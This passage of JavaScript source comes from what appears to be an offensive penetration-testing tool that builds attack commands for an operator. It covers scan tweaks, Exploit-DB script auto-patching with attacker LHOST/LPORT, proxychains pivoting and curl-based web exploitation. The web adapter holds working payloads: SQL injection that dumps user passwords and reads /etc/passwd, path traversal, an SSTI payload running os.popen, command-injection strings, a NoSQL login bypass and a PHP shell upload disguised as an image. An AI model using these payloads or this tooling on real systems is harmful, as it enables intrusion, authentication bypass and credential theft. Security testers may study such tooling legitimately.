            if (spcNum !== 22 && spcf.value && /^ssh/i.test(String(spcf.value.service || ''))) { altSshCliPort = spcNum; break; }
          }
        }
        if (altSshCliPort) {
          outCmd = outCmd.replace(/^(\s*(?:sshpass\s+(?:-p\s*(?:'[^']*'|"[^"]*"|\S+)|-[ef])\s+)?ssh)\s+/i, '$1 -p ' + altSshCliPort + ' ');
        }
      }
    }
    if (/\bbloodhound-python\b/i.test(outCmd)) {
      var bhBlockerSkew = !!(facts && typeof facts.has === 'function' && facts.has('blocker.clock_skew'));
      var bhIsPth = /\s--hashes\b/i.test(outCmd);
      var bhTarget = ctx.target || (opts && opts.target) || '';
      var bhSocksOnly = _hasActiveSocksOnlyPivot(facts, bhTarget, opts);
      var bhAnyPivot = bhSocksOnly || !!(facts && typeof facts.has === 'function' && (
        facts.has('tunnel.route') || facts.has('tunnel.socks') || facts.has('pivot.tunnel.active')
        || (typeof facts.values === 'function' && (facts.values('tunnel.reachable_via_pivot') || []).some(function (pv) { return pv && pv.active !== false; }))
      ));
      if ((bhIsPth || bhBlockerSkew) && !/(?:^|\s)(?:-k|--kerberos|--auth-method)\b/i.test(outCmd)) {
        outCmd += ' --auth-method ntlm';
      }
      if ((bhSocksOnly || ((bhIsPth || bhBlockerSkew) && bhAnyPivot)) && !/(?:^|\s)--dns-tcp\b/i.test(outCmd)) {
        outCmd += ' --dns-tcp';
      }
    }
    var nvsEng = (opts && opts.engagement) || (OBOL.store && OBOL.store.active ? OBOL.store.active() : null);
    var nvsAllTargetsView = !nvsEng || !nvsEng.activeTarget || nvsEng.activeTarget === 'ALL';
    if (nvsAllTargetsView && opts && opts.action && opts.action.id === 'nmap-version-scripts'
        && opts.extra && Array.isArray(opts.extra._sweepHosts) && opts.extra._sweepHosts.length >= 2) {
      var selIpsVer = String(ctx.target || '').trim().split(/\s+/).filter(Boolean);
      if (selIpsVer.length >= 2 && /\bnmap\b/i.test(outCmd) && /(?:\s|^)-p\s+\S+/.test(outCmd)) {
        var perHostSpecs = [];
        for (var shi = 0; shi < selIpsVer.length; shi++) {
          var sip = selIpsVer[shi];
          var shObj = null;
          for (var hki = 0; hki < opts.extra._sweepHosts.length; hki++) {
            if (opts.extra._sweepHosts[hki] && opts.extra._sweepHosts[hki].ip === sip) { shObj = opts.extra._sweepHosts[hki]; break; }
          }
          var sPortsRaw = (shObj && Array.isArray(shObj.openPorts) && shObj.openPorts.length) ? shObj.openPorts : openPorts(facts, sip);
          var sLow = sPortsRaw.filter(function (pn) { return pn < 49152; });
          var sUse = (sLow.length > 0 && (sPortsRaw.length - sLow.length) >= 3) ? sLow : sPortsRaw;
          if (sUse.length) perHostSpecs.push({ ip: sip, portsStr: sUse.join(',') });
        }
        var uniquePortSets = {};
        perHostSpecs.forEach(function (sp) { uniquePortSets[sp.portsStr] = 1; });
        if (perHostSpecs.length >= 2 && Object.keys(uniquePortSets).length >= 2) {
          var tmplRaw = String(text || '');
          outCmd = perHostSpecs.map(function (sp) {
            var seg = tmplRaw.replace(/(\bnmap-version(?:-all)?|\bnmap-aggressive)\.txt\b/gi, '$1-' + sp.ip + '.txt');
            var subOpts = Object.assign({}, opts, {
              _prebuiltCtx: Object.assign({}, ctx, {
                target: sp.ip,
                nmap_ports: sp.portsStr,
                nmap_nse_scripts: buildNmapNseScripts(sp.portsStr, null)
              }),
              extra: Object.assign({}, opts.extra, {
                _sweepHosts: undefined,
                target: sp.ip,
                nmap_ports: sp.portsStr,
                nmap_nse_scripts: buildNmapNseScripts(sp.portsStr, null)
              })
            });
            return fillTemplate(seg, facts, subOpts);
          }).join(' ; ');
        }
      }
    }
    return outCmd;
  }

  // -- Loadout command-rewrite ------------------------------------------------------
  // Once the operator has synced their box (Loadout), rewrite a filled command to THEIR box's reality:
  //   - tool invocation: impacket-psexec <-> psexec.py <-> python3 .../psexec.py; nxc <-> netexec <-> crackmapexec
  //   - wordlist paths: the real rockyou / SecLists location on this box
  // Conservative + reversible: only a recognized ARSENAL variant appearing as a STANDALONE token is
  // swapped, and only for the actual invocation the box reported; anything un-synced or unknown is left
  // exactly as authored (today's behavior). Reads the per-browser profile from localStorage (so it needs
  // none of the lazy arsenal.js); a profile may be passed explicitly (tests / callers that already have it).
  var _arsenalRaw = null;
  var _arsenalParsed = null;
  function _arsenalProfile() {
    try {
      var raw = typeof localStorage !== 'undefined' ? localStorage.getItem('obol.arsenal-profile') : null;
      if (!raw) { _arsenalRaw = null; _arsenalParsed = null; return null; }
      if (raw === _arsenalRaw) return _arsenalParsed;
      _arsenalRaw = raw;
      _arsenalParsed = JSON.parse(raw);
      return _arsenalParsed;
    } catch (e) { return null; }
  }
  function _reEsc(s) { return String(s).replace(/[.*+?^${}()|[\]\\]/g, '\\$&'); }
  function applyArsenal(filled, action, prof) {
    if (!filled) return filled;
    prof = prof || _arsenalProfile();
    if (!prof) return filled;
    var A = (root.OBOL && root.OBOL.ARSENAL) || {};
    var ptools = prof.tools || {};
    var rawTools = [];
    if (action) {
      if (action.tools && action.tools.length) rawTools = rawTools.concat(action.tools);
      if (action.tool) rawTools.push(action.tool);
      if (action.cmdTool) rawTools.push(action.cmdTool);
    }
    // Also inspect standalone command tokens in `filled` so multi-tool pipelines and per-variant tools rewrite cleanly.
    String(filled).split(/[\s|;&()`"']+/).forEach(function (tok) {
      if (!tok || tok.charAt(0) === '-') return;
      var base = tok.split('/').pop().toLowerCase();
      if (A[base]) rawTools.push(base);
      else if (base.slice(-3) === '.py' && A[base.slice(0, -3)]) rawTools.push(base.slice(0, -3));
    });
    var seenKey = {};
    rawTools.forEach(function (t) {
      if (!t) return;
      var tl = String(t).toLowerCase();
      var e = A[tl] || (tl.slice(-3) === '.py' ? A[tl.slice(0, -3)] : null);
      if (!e || seenKey[e.key]) return;
      if (e.class === 'stage-win' || e.class === 'stage-lin' || e.class === 'material') return;
      seenKey[e.key] = 1;
      var rec = ptools[e.key];
      var inv = rec && rec.present && rec.invocation;
      if (!inv || /^\/usr\/(?:include|lib)/.test(inv) || /^\/.*\.(?:exe|ps1|bat|msi)$/i.test(inv)) return;
      // Guard older profiles where a cloned git repo recorded its bare lowercase key instead of a script invocation
      if (rec.via === 'cloned' && inv === e.key && e.canonical && e.canonical !== e.key) {
        inv = rec.path ? ('python3 ' + rec.path.replace(/\/+$/, '') + '/' + e.canonical) : e.canonical;
      }
      var variants = (e.variants && e.variants.length) ? e.variants.slice() : [e.canonical || e.key];
      if (e.canonical && variants.indexOf(e.canonical) < 0) variants.push(e.canonical);
      var pyVariants = variants.filter(function (x) { return x && x.slice(-3).toLowerCase() === '.py'; });
      var uniqPy = {};
      pyVariants.forEach(function (x) {
        var xl = x.toLowerCase();
        if (xl !== 'poc.py' && xl !== 'exploit.py') uniqPy[xl] = 1;
      });
      var multiPyRepo = Object.keys(uniqPy).length > 1;
      variants.forEach(function (v) {
        if (!v) return;
        var vl = v.toLowerCase();
        var vInv = inv;
        if (rec.scripts && rec.scripts[vl]) {
          var sp = rec.scripts[vl];
          vInv = (sp.slice(-3).toLowerCase() === '.py' && sp.indexOf('python') !== 0) ? ('python3 ' + sp) : sp;
        } else if (multiPyRepo && vl.slice(-3) === '.py') {
          var invBase = inv.split('/').pop().toLowerCase();
          if (invBase !== vl && inv.indexOf('/') >= 0) {
            var dirPart = inv.slice(0, inv.lastIndexOf('/'));
            if (dirPart.indexOf('python') !== 0 && vl.slice(-3) === '.py') dirPart = 'python3 ' + dirPart;
            vInv = dirPart + '/' + v;
          } else if (rec.dir) {
            vInv = 'python3 ' + String(rec.dir).replace(/\/+$/, '') + '/' + v;
          }
        }
        var isPy = vl.slice(-3) === '.py' || vInv.indexOf('python') === 0;
        if (isPy) {
          var pyRe = new RegExp('(^|\\s)(?:python3?\\s+)?(?:(?:\\$HOME|~|\\/opt|\\/usr\\/local|\\/usr\\/share|\\/home\\/[^\\s"\';|&\\/]+)\\/[^\\s"\';|&]*\\/)?' + _reEsc(v) + '(?=\\s|$)', 'gi');
          filled = filled.replace(pyRe, function (m, lead, offset, full) {
            var prev = full.slice(0, offset).trim().split(/\s+/).pop() || '';
            if (/^-[efsxr]$/.test(prev)) return m;
            return lead + vInv;
          });
          if (e.key === 'aerospike-udf-rce' && rec.dir) {
            filled = filled.replace(/(?:~|\$HOME)\/tools\/CVE-2020-13151\/poc\.lua\b/g, String(rec.dir).replace(/\/+$/, '') + '/poc.lua');
          }
        } else if (v !== vInv) {
          filled = filled.replace(new RegExp('(^|\\s)' + _reEsc(v) + '(?=\\s|$)', 'g'), '$1' + vInv);
        }
      });
    });
    var wl = prof.wordlists || {};
    if (wl.rockyou) {
      filled = filled.replace(/\/usr\/share\/wordlists\/rockyou\.txt(?:\.gz)?/g, wl.rockyou)
                     .replace(/(^|\s)rockyou\.txt(?=\s|$)/g, '$1' + wl.rockyou);
    }
    if (wl.seclists) {
      filled = filled.replace(/\/usr\/share\/(?:wordlists\/)?(?:seclists|SecLists)\b/g, wl.seclists);
    }
    if (ptools.searchsploit && ptools.searchsploit.present && !/\bsearchsploit\s+-m\b/.test(filled)) {
      var edbM = /^(?:python[23]?|ruby|perl|bash|sh)\s+(\d{4,6})\.(py|rb|pl|sh)(?=\s|$)/.exec(filled);
      if (edbM) {
        var edbId = edbM[1], edbFn = edbM[1] + '.' + edbM[2];
        var ssInv = ptools.searchsploit.invocation || 'searchsploit';
        filled = '([ -f ' + edbFn + ' ] || ' + ssInv + ' -m ' + edbId + ' >/dev/null 2>&1) && ' + filled;
      }
    }
    return filled;
  }

  // ---- Pillar 6 Helpers: SOCKS auto-wrap (6.1), Exploit-DB safe-copy auto-patcher (6.4), Tier A web form/CSRF wiring (6.6) ----
  var _LOCAL_OR_LISTENER_CMD_RE = /^(?:\(|git\s+clone\b|uv\s+(?:pip|venv)\b|(?:sudo\s+)?(?:hashcat|john|searchsploit|msfvenom|gcc|g\+\+|clang|[A-Za-z0-9_-]*mingw32-gcc|javac|2to3|dos2unix|cp|mv|rm|mkdir|chmod|chown|sed|awk|grep|egrep|fgrep|cat|head|tail|sort|uniq|cut|tr|echo|printf|base64|xxd|file|strings|unzip|7z[ar]?|tar|impacket-secretsdump\b[^\n]*\bLOCAL|openssl\s+(?:passwd|enc|dgst|x509|req|pkcs12|rsa)|python3?\s+-m\s+(?:http\.server|py_compile|venv)|\/tmp\/(?:edb-venv\d*|obol-py312)\/bin\/pip|pip3?\s+install|nc\s+-[A-Za-z]*l|ncat\s+-[A-Za-z]*l|rlwrap\s+nc|socat\s+TCP-LISTEN|chisel\s+server|ligolo-proxy|sshuttle|ip\s+(?:route|tuntap|link|addr)|responder|tcpdump)\b)/i;

  function _factValsForTarget(facts, kind, targetIp) {
    if (!facts) return [];
    var out = [];
    var wantScope = targetIp ? ('host:' + String(targetIp).trim()) : '';
    if (Array.isArray(facts.facts)) {
      for (var i = 0; i < facts.facts.length; i++) {
        var f = facts.facts[i];
        if (!f || f.state !== 'supported' || f.kind !== kind) continue;
        if (wantScope && f.scope && f.scope !== wantScope && f.scope !== 'host:target') continue;
        if (f.value && typeof f.value === 'object') out.push(f.value);
      }
      return out;
    }
    if (typeof facts.values === 'function') return facts.values(kind) || [];
    return out;
  }

  function _buildEdbCliArgs(cliFlags, ctx) {
    if (!Array.isArray(cliFlags) || !cliFlags.length) return '';
    var lowerMap = Object.create(null);
    cliFlags.forEach(function (fl) { lowerMap[String(fl).toLowerCase()] = fl; });
    function pick(cands) {
      for (var i = 0; i < cands.length; i++) {
        if (lowerMap[cands[i]]) return lowerMap[cands[i]];
      }
      return '';
    }
    var parts = [];
    var urlFlag = pick(['--url', '-u', '--target-url', '--base-url', '--uri']);
    var hostFlag = !urlFlag ? pick(['--rhost', '--target', '--host', '-t', '-h']) : '';
    var portFlag = hostFlag ? pick(['--rport', '--port', '-p']) : '';
    var lhostFlag = pick(['--lhost', '--lh', '--attacker', '--callback-ip', '--reverse-ip']);
    var lportFlag = pick(['--lport', '--lp', '--callback-port', '--reverse-port']);
    var userFlag = pick(['--username', '--user']);
    var passFlag = pick(['--password', '--pass']);

    if (urlFlag && (ctx.url || ctx.web_origin || ctx.target)) {
      parts.push(urlFlag + ' ' + (ctx.url || ctx.web_origin || ('http://' + ctx.target)));
    } else if (hostFlag && ctx.target) {
      parts.push(hostFlag + ' ' + ctx.target);
      if (portFlag && (ctx.web_port || ctx.port)) parts.push(portFlag + ' ' + (ctx.web_port || ctx.port));
    }
    if (userFlag && ctx.user) parts.push(userFlag + ' ' + shellQuote(ctx.user, 'bash'));
    if (passFlag && ctx.password) parts.push(passFlag + ' ' + shellQuote(ctx.password, 'bash'));
    if (lhostFlag && ctx.lhost) parts.push(lhostFlag + ' ' + ctx.lhost);
    if (lportFlag && ctx.lport) parts.push(lportFlag + ' ' + ctx.lport);
    return parts.length ? (' ' + parts.join(' ')) : '';
  }

  function _adaptEdbCommand(action, index, currentFilled, facts, ctx) {
    if (!action || action.id !== 'edb-run-adapted-exploit' || index !== 0 || !currentFilled) return null;
    var inspList = _factValsForTarget(facts, 'exploit.script_inspected', ctx && ctx.target);
    if (!inspList.length) return null;
    var insp = inspList[inspList.length - 1];
    for (var i = inspList.length - 1; i >= 0; i--) {
      if (ctx && ctx.edb_file && inspList[i].edb_file === ctx.edb_file) { insp = inspList[i]; break; }
    }
    if (!insp) return null;
    var origFile = insp.edb_file || (ctx && ctx.edb_file) || 'exploit.py';
    var lang = String(insp.lang || '').toLowerCase();
    var runner = (lang === 'ruby' || /\.rb$/i.test(origFile)) ? 'ruby'
      : (lang === 'perl' || /\.pl$/i.test(origFile)) ? 'perl'
      : (lang === 'php' || /\.php$/i.test(origFile)) ? 'php'
      : (lang === 'bash' || /\.sh$/i.test(origFile)) ? 'bash'
      : 'python3';
    var plan = insp.patch_plan || {};
    var hardcoded = Array.isArray(insp.hardcoded_constants) ? insp.hardcoded_constants : (Array.isArray(plan.hardcoded) ? plan.hardcoded : []);
    var cliFlags = Array.isArray(insp.cli_flags) ? insp.cli_flags : [];
    var maxArgv = Number(insp.sys_argv_count || 0);
    var needsConstPatch = plan.needs_const_patch !== undefined ? !!plan.needs_const_patch : (hardcoded.length > 0 && cliFlags.length === 0 && maxArgv === 0 && lang !== 'c' && lang !== 'cpp');
    var stripBurpProxy = plan.strip_burp_proxy !== undefined ? !!plan.strip_burp_proxy : (Array.isArray(insp.hazards) && insp.hazards.indexOf('burp_proxy') >= 0);

    if (needsConstPatch || stripBurpProxy) {
      var workFile = plan.working_copy || (/\.[A-Za-z0-9]+$/.test(origFile) ? origFile.replace(/(\.[A-Za-z0-9]+)$/, '_obol$1') : (origFile + '_obol'));
      var sedExprs = [];
      var summaryParts = [];
      var assignSep = (runner === 'bash') ? '=' : ' = ';
      if (needsConstPatch) {
        for (var hi = 0; hi < hardcoded.length; hi++) {
          var hc = hardcoded[hi];
          if (!hc || !hc.name) continue;
          var nk = hc.name.toLowerCase();
          var val = '';
          if (nk === 'url' || nk === 'target_url' || nk === 'base_url') {
            val = (ctx && (ctx.url || ctx.web_origin)) || ((ctx && ctx.target) ? ('http://' + ctx.target) : '');
          } else if (nk === 'target' || nk === 'target_ip' || nk === 'host' || nk === 'rhost' || nk === 'victim' || nk === 'victim_ip') {
            val = (ctx && ctx.target) || '';
          } else if (nk === 'rport') {
            val = String((ctx && (ctx.web_port || ctx.port)) || '80');
          } else if (nk === 'lhost' || nk === 'attacker' || nk === 'attacker_ip' || nk === 'srvhost') {
            val = (ctx && ctx.lhost) || '';
          } else if (nk === 'lport' || nk === 'srvport') {
            val = String((ctx && ctx.lport) || '4444');
          }
          if (!val || String(val).indexOf('{{') >= 0) continue;
          var lhsPat = (hc.dollar ? '\\\\\\$' : '') + _reEsc(hc.name);
          var lhsRep = (hc.dollar ? '\\$' : '') + hc.name;
          if (hc.numeric && /^\d+$/.test(String(val))) {
            sedExprs.push("s|^([[:space:]]*)" + lhsPat + "[[:space:]]*=[[:space:]]*(['\"][0-9]+['\"]|[0-9]+)|\\1" + lhsRep + assignSep + String(val) + "|");
          } else {
            var safeVal = String(val).replace(/\\/g, '\\\\').replace(/"/g, '\\"').replace(/&/g, '\\&').replace(/\|/g, '\\|');
            sedExprs.push("s|^([[:space:]]*)" + lhsPat + "[[:space:]]*=[[:space:]]*['\"][^'\"]*['\"]|\\1" + lhsRep + assignSep + "'" + safeVal + "'|");
          }
          summaryParts.push((hc.dollar ? '$' : '') + hc.name + '=' + val);
        }
      }
      if (stripBurpProxy) {
        sedExprs.push("s|^([[:space:]]*)proxies[[:space:]]*=[[:space:]]*\\{[^}]*\\}|\\1proxies = {}|g");
        sedExprs.push("s|,[[:space:]]*proxies[[:space:]]*=[[:space:]]*proxies\\b||g");
        summaryParts.push('proxies={}');
      }
      if (sedExprs.length) {
        var cliTail = (!needsConstPatch && cliFlags.length) ? _buildEdbCliArgs(cliFlags, ctx || {}) : '';
        return {
          filled: 'cp ' + origFile + ' ' + workFile + ' && sed -i -E "' + sedExprs.join('; ') + '" ' + workFile + ' && ' + runner + ' ' + workFile + cliTail,
          edbPatchSummary: 'Safe copy ' + workFile + ' auto-patched (' + summaryParts.join(', ') + '; ' + origFile + ' untouched)'
        };
      }
    }

    if (cliFlags.length) {
      var builtArgs = _buildEdbCliArgs(cliFlags, ctx || {});
      if (builtArgs) {
        return {
          filled: runner + ' ' + origFile + builtArgs,
          edbPatchSummary: ''
        };
      }
    } else if (maxArgv > 0 && ctx && ctx.target) {
      var posArgs = [ctx.url || ('http://' + ctx.target)];
      if (maxArgv >= 2 && ctx.lhost) posArgs.push(ctx.lhost);
      if (maxArgv >= 3 && ctx.lport) posArgs.push(String(ctx.lport));
      return {
        filled: runner + ' ' + origFile + ' ' + posArgs.join(' '),
        edbPatchSummary: ''
      };
    }
    return null;
  }

  function _selectWebSpec(actionId, facts, ctx, opts) {
    var tgt = ctx && ctx.target;
    var formFacts = _factValsForTarget(facts, 'web.forms_discovered', tgt);
    var reqFacts = _factValsForTarget(facts, 'web.http_request_captured', tgt);
    if (!formFacts.length && !reqFacts.length) return null;

    var allForms = [], allLinks = [], baseOrigin = '';
    formFacts.forEach(function (fv) {
      if (fv.baseOrigin && !baseOrigin) baseOrigin = fv.baseOrigin;
      if (Array.isArray(fv.forms)) fv.forms.forEach(function (fm) { allForms.push(fm); });
      if (Array.isArray(fv.links)) fv.links.forEach(function (lk) { allLinks.push(lk); });
    });
    var latestReq = reqFacts.length ? reqFacts[reqFacts.length - 1] : null;
    var origin = (latestReq && latestReq.origin) || baseOrigin || (ctx && ctx.web_origin) || ('http://' + ((ctx && ctx.target) || '127.0.0.1'));
    var cookieJar = ((ctx && ctx.lootdir) || 'loot') + '/cookies.txt';

    var selForm = null;
    if (allForms.length) {
      var wantedIdx = (opts && typeof opts.selectedFormIdx === 'number') ? opts.selectedFormIdx : -1;
      if (wantedIdx >= 0 && wantedIdx < allForms.length) {
        selForm = allForms[wantedIdx];
      } else if (actionId === 'file-upload') {
        for (var fi = 0; fi < allForms.length; fi++) {
          if (allForms[fi].hasFile || allForms[fi].isMultipart) { selForm = allForms[fi]; break; }
        }
      } else if (actionId === 'nosql-injection') {
        for (var ni = 0; ni < allForms.length; ni++) {
          if (/login|auth|signin/i.test(allForms[ni].action) || (allForms[ni].userFields || []).some(function (uf) { return uf.type === 'password'; })) {
            selForm = allForms[ni];
            break;
          }
        }
      }
      if (!selForm && !(actionId === 'file-upload' && latestReq && latestReq.boundary)) selForm = allForms[0];
    }

    return {
      origin: origin,
      cookieJar: cookieJar,
      form: selForm,
      forms: allForms,
      links: allLinks,
      req: latestReq
    };
  }

  function _pickParamName(fields, preferRe) {
    if (!Array.isArray(fields) || !fields.length) return '';
    if (preferRe) {
      for (var i = 0; i < fields.length; i++) {
        if (preferRe.test(fields[i].name)) return fields[i].name;
      }
    }
    return fields[0].name || '';
  }

  function _csrfFlags(csrfFields, mode) {
    if (!Array.isArray(csrfFields) || !csrfFields.length) return '';
    return csrfFields.map(function (cf) {
      var pair = cf.name + '=' + (cf.value || '');
      if (mode === 'multipart') return ' -F ' + shellQuote(pair, 'bash');
      return ' --data-urlencode ' + shellQuote(pair, 'bash');
    }).join('');
  }

  function _adaptWebExploitCommand(action, index, currentFilled, facts, ctx, opts) {
    if (!action || !currentFilled) return null;
    var aid = action.id;
    if (aid !== 'sqli-basics' && aid !== 'manual-sqli-exploitation' && aid !== 'lfi-probe' && aid !== 'file-upload' && aid !== 'ssti' && aid !== 'nosql-injection' && aid !== 'command-injection') {
      return null;
    }
    var spec = _selectWebSpec(aid, facts, ctx, opts);
    if (!spec) return null;
    var cookieFlags = (spec.req && spec.req.cookies && !spec.form)
      ? (' -H ' + shellQuote('Cookie: ' + spec.req.cookies, 'bash'))
      : (' -b ' + spec.cookieJar + ' -c ' + spec.cookieJar);

    if (aid === 'file-upload') {
      var upEndpoint = '';
      var fileField = '';
      var extraMultipart = '';
      if (spec.form && (spec.form.hasFile || spec.form.isMultipart)) {
        upEndpoint = spec.origin + spec.form.action;
        fileField = (spec.form.fileFields && spec.form.fileFields[0] && spec.form.fileFields[0].name) || 'file';
        extraMultipart = _csrfFlags(spec.form.csrfFields, 'multipart');
        (spec.form.userFields || []).forEach(function (uf) {
          if (uf.value) extraMultipart += ' -F ' + shellQuote(uf.name + '=' + uf.value, 'bash');
        });
      } else if (spec.req && spec.req.boundary) {
        var reqUpPath = spec.req.pathname || spec.req.path || '/';
        upEndpoint = spec.req.origin + reqUpPath;
        var mpFile = (spec.req.params || []).filter(function (p) { return p.loc === 'multipart' && p.filename !== undefined && p.filename !== ''; })[0];
        fileField = (mpFile && mpFile.name) || 'file';
        (spec.req.params || []).forEach(function (p) {
          if (p.loc === 'multipart' && (!mpFile || p.name !== mpFile.name) && p.value) {
            extraMultipart += ' -F ' + shellQuote(p.name + '=' + p.value, 'bash');
          }
        });
      }
      if (!upEndpoint) return null;
      if (index === 0) {
        return { filled: 'curl -skL' + cookieFlags + ' -F ' + shellQuote(fileField + '=@test.txt', 'bash') + extraMultipart + ' ' + shellQuote(upEndpoint, 'bash'), webTargetSummary: 'POST ' + upEndpoint + ' (' + fileField + ')' };
      }
      if (index === 1) {
        return { filled: 'curl -skL' + cookieFlags + ' -F ' + shellQuote(fileField + '=@shell.php;type=image/png', 'bash') + extraMultipart + ' ' + shellQuote(upEndpoint, 'bash'), webTargetSummary: 'POST ' + upEndpoint + ' (' + fileField + ')' };
      }
      return null;
    }

    if (aid === 'nosql-injection' && index === 0) {
      if (spec.form) {
        var uFields = spec.form.userFields || [];
        var userF = _pickParamName(uFields, /user|email|login|account|uid/i) || 'user';
        var passF = _pickParamName(uFields.filter(function (f) { return f.name !== userF; }), /pass|pwd|secret/i) || 'pass';
        var loginUrl = spec.origin + spec.form.action;
        var csrfBody = (spec.form.csrfFields || []).map(function (cf) { return encodeURIComponent(cf.name) + '=' + encodeURIComponent(cf.value || ''); }).join('&');
        var bodyStr = userF + '[$ne]=x&' + passF + '[$ne]=x' + (csrfBody ? ('&' + csrfBody) : '');
        return { filled: 'curl -skL -i' + cookieFlags + ' -X ' + spec.form.method + ' ' + shellQuote(loginUrl, 'bash') + ' -d ' + shellQuote(bodyStr, 'bash'), webTargetSummary: spec.form.method + ' ' + spec.form.action + ' (' + userF + ', ' + passF + ')' };
      }
      if (spec.req && spec.req.params && spec.req.params.length >= 2) {
        var reqPath = spec.req.pathname || spec.req.path || '/';
        var rLoginUrl = spec.req.origin + reqPath;
        var rU = spec.req.params[0].name, rP = spec.req.params[1].name;
        if (spec.req.params[0].loc === 'json') {
          var jPayload = '{"' + rU + '":{"$ne":null},"' + rP + '":{"$ne":null}}';
          return { filled: 'curl -skL -i' + cookieFlags + ' -X ' + spec.req.method + " -H 'Content-Type: application/json' " + shellQuote(rLoginUrl, 'bash') + ' -d ' + shellQuote(jPayload, 'bash'), webTargetSummary: spec.req.method + ' ' + reqPath + ' (JSON ' + rU + ', ' + rP + ')' };
        }
      }
      return null;
    }

    // Parameterized GET link / form / captured request adaptation for SQLi, LFI, SSTI, CMDi
    var preferMap = {
      'sqli-basics': /id|item|cat|prod|user|uid|num|order|sort|q|search|query/i,
      'manual-sqli-exploitation': /id|item|cat|prod|user|uid|num|order|sort|q|search|query/i,
      'lfi-probe': /page|file|path|view|include|inc|doc|template|tpl|lang|module|dir|read/i,
      'ssti': /name|user|template|tpl|title|msg|message|content|preview|text|q/i,
      'command-injection': /ip|host|ping|addr|target|cmd|exec|domain|url|file|dest/i
    };
    var prefRe = preferMap[aid];
    var method = 'GET', endpoint = '', paramName = '', baseVal = '1', extraFlags = '';

    if (aid === 'lfi-probe' && spec.links && spec.links.length) {
      var lfiLink = spec.links[0];
      for (var li = 0; li < spec.links.length; li++) {
        if (spec.links[li].params.some(function (p) { return prefRe.test(p.name); })) { lfiLink = spec.links[li]; break; }
      }
      method = 'GET';
      endpoint = spec.origin + lfiLink.pathname;
      paramName = _pickParamName(lfiLink.params, prefRe);
      var lpMatch = lfiLink.params.filter(function (p) { return p.name === paramName; })[0];
      baseVal = (lpMatch && lpMatch.value) || '1';
    } else if (spec.form && (spec.form.userFields || []).length) {
      method = spec.form.method || 'GET';
      endpoint = spec.origin + spec.form.action;
      paramName = _pickParamName(spec.form.userFields, prefRe);
      var ufMatch = spec.form.userFields.filter(function (f) { return f.name === paramName; })[0];
      baseVal = (ufMatch && ufMatch.value) || '1';
      extraFlags = _csrfFlags(spec.form.csrfFields, 'urlencoded');
      spec.form.userFields.forEach(function (uf) {
        if (uf.name !== paramName) extraFlags += ' --data-urlencode ' + shellQuote(uf.name + '=' + (uf.value || 'test'), 'bash');
      });
    } else if (spec.links && spec.links.length) {
      var bestLink = spec.links[0];
      for (var li2 = 0; li2 < spec.links.length; li2++) {
        if (spec.links[li2].params.some(function (p) { return prefRe && prefRe.test(p.name); })) { bestLink = spec.links[li2]; break; }
      }
      method = 'GET';
      endpoint = spec.origin + bestLink.pathname;
      paramName = _pickParamName(bestLink.params, prefRe);
      var bpMatch = bestLink.params.filter(function (p) { return p.name === paramName; })[0];
      baseVal = (bpMatch && bpMatch.value) || '1';
    } else if (spec.req && spec.req.params && spec.req.params.length) {
      var nonMp = spec.req.params.filter(function (p) { return p.loc === 'query' || p.loc === 'body'; });
      if (nonMp.length) {
        method = nonMp[0].loc === 'body' ? spec.req.method : 'GET';
        endpoint = spec.req.origin + (spec.req.pathname || spec.req.path || '/');
        paramName = _pickParamName(nonMp, prefRe);
        var rpMatch = nonMp.filter(function (p) { return p.name === paramName; })[0];
        baseVal = (rpMatch && rpMatch.value) || '1';
      }
    }

    if (!endpoint || !paramName) return null;
    var payload = '';
    if (aid === 'sqli-basics') {
      payload = index === 0 ? (baseVal + "'") : (index === 1 ? (baseVal + ' AND 1=1-- -') : (baseVal + ' UNION SELECT 1,2,3-- -'));
    } else if (aid === 'manual-sqli-exploitation') {
      var payloads = [
        baseVal + ' ORDER BY 5-- -',
        '0 UNION SELECT 1,2,3,4,5-- -',
        '0 UNION SELECT 1,@@version,database(),current_user(),5-- -',
        '0 UNION SELECT 1,group_concat(username,0x3a,password),3,4,5 FROM users-- -',
        baseVal + ' AND IF(SUBSTRING((SELECT password FROM users LIMIT 1),1,1)=0x61,SLEEP(3),0)-- -',
        '0 UNION SELECT 1,LOAD_FILE(0x2f6574632f706173737764),3,4,5-- -'
      ];
      payload = payloads[index] || payloads[0];
    } else if (aid === 'lfi-probe') {
      payload = index === 0 ? '../../../../etc/passwd' : (index === 1 ? '....//....//....//etc/passwd' : 'php://filter/convert.base64-encode/resource=index');
    } else if (aid === 'ssti') {
      payload = index === 0 ? '{{7*7}}' : (index === 1 ? '{{config}}' : "{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read()}}");
    } else if (aid === 'command-injection') {
      if (index === 0) payload = '127.0.0.1;id';
      else if (index === 2) payload = '127.0.0.1;cat${IFS}/etc/passwd';
      else return null;
    }

    if (!payload) return null;
    var verbFlags = method === 'GET' ? ' -G' : (' -X ' + method);
    var cmdOut = 'curl -skL' + cookieFlags + verbFlags + ' ' + shellQuote(endpoint, 'bash') + ' --data-urlencode ' + shellQuote(paramName + '=' + payload, 'bash') + extraFlags;
    return {
      filled: cmdOut,
      webTargetSummary: method + ' ' + endpoint.replace(/^https?:\/\/[^\/]+/, '') + ' (' + paramName + ')'
    };
  }

  function _hasActiveSocksOnlyPivot(facts, targetIp, opts) {
    if (opts && opts.viaSocks === false) return false;
    if (opts && opts.viaSocks === true) return true;
    if (!facts) return false;
    var pivVals = _factValsForTarget(facts, 'tunnel.reachable_via_pivot', targetIp);
    for (var i = 0; i < pivVals.length; i++) {
      var pv = pivVals[i];
      if (!pv || pv.active === false) continue;
      if (pv.tunnelKind === 'route') return false;
      if (pv.tunnelKind === 'socks') return true;
      if (/\b(?:ligolo|sshuttle)\b/i.test(String(pv.via || ''))) return false;
      if (/\b(?:chisel|socks|ssh-dynamic)\b|ssh\s+-D/i.test(String(pv.via || ''))) return true;
    }
    return false;
  }

  function _proxychainsPrefix(arsenalProf) {
    var prof = arsenalProf !== undefined ? arsenalProf : _arsenalProfile();
    if (prof && prof.proxychains_tor_default) {
      return 'proxychains4 -q -f ~/.obol/proxychains.conf ';
    }
    return 'proxychains4 -q ';
  }

  function _wrapSegmentForSocks(seg, arsenalProf) {
    var s = String(seg || '').trim();
    if (!s || /^proxychains4?\b/i.test(s) || _LOCAL_OR_LISTENER_CMD_RE.test(s)) return null;
    var envPrefix = '';
    var envM = /^((?:[A-Za-z_][A-Za-z0-9_]*=(?:"[^"]*"|'[^']*'|[^\s"']+)\s+)+)([\s\S]+)$/.exec(s);
    var rest = s;
    if (envM) {
      envPrefix = envM[1];
      rest = envM[2];
    }
